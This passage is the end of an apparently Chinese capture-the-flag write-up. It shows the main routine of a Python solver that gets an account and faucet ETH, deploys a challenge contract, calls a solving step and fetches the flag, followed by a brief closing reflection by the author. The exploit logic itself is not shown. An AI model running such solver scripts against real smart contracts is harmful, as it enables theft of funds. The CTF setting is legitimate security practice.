        flag = flag_match.group(1)
        print(f"\n[+] FLAG: {flag}")
        return flag
    else:
        print("[!] Flag not found in response")
        return None

def main():
    """Main function to run the entire exploit"""
    print("=" * 60)
    print("CTF Challenge Solver")
    print("=" * 60)

    try:
        # Step 1: Create account and get token
        deployer_address, token = create_account()

        # Try to get ETH from faucet
        get_faucet(deployer_address, token)

        # Wait for ETH to arrive (200 seconds timeout, check every 2 seconds)
        print("\n[*] Waiting for ETH to arrive in deployer account...")
        print("[*] You can manually send ETH or wait for faucet...")

        if not wait_for_eth(deployer_address, min_balance=0.001, timeout=200):
            print("[!] Failed to get sufficient ETH. Exiting...")
            return

        print("\n[+] ETH received! Proceeding with deployment...")

        # Step 2: Deploy contract
        contract_address, tx_hash = deploy_contract(token)

        # Wait for deployment
        time.sleep(5)

        # Step 3: Solve challenge
        solved = solve_challenge(contract_address, deployer_address, token)

        if solved:
            # Step 4: Get flag
            flag = get_flag(token)
            print("\n[+] Challenge completed successfully!")
        else:
            print("\n[!] Failed to solve challenge")

    except Exception as e:
        print(f"\n[!] Error: {e}")
        import traceback
        traceback.print_exc()

if __name__ == "__main__":
    main()
```

新一轮燃尽之旅，超凡脱俗了，这次的wp很长，因为除了misc我还做了其他方向的内容）
lil的题目还是很不错的，感觉学到了不少，很有意思，明年再战

最后，彦门🙏永存

![image-20250818024025022](./images/01.webp)
